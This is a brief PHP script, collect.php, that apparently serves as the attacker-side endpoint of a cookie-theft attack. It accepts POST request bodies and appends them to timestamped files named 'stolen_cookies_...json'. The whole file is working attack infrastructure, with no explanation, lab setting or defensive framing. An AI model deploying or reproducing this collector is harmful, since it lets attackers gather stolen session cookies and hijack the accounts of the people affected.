<?php
// collect.php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = file_get_contents('php://input');
    
    // Log the data to a file
    $logFile = 'stolen_cookies_' . date('Y-m-d_H-i-s') . '.json';
    file_put_contents($logFile, $data . "\n", FILE_APPEND);
    
    echo "OK";
} else {
    http_response_code(405);
    echo "Method Not Allowed";
}
?>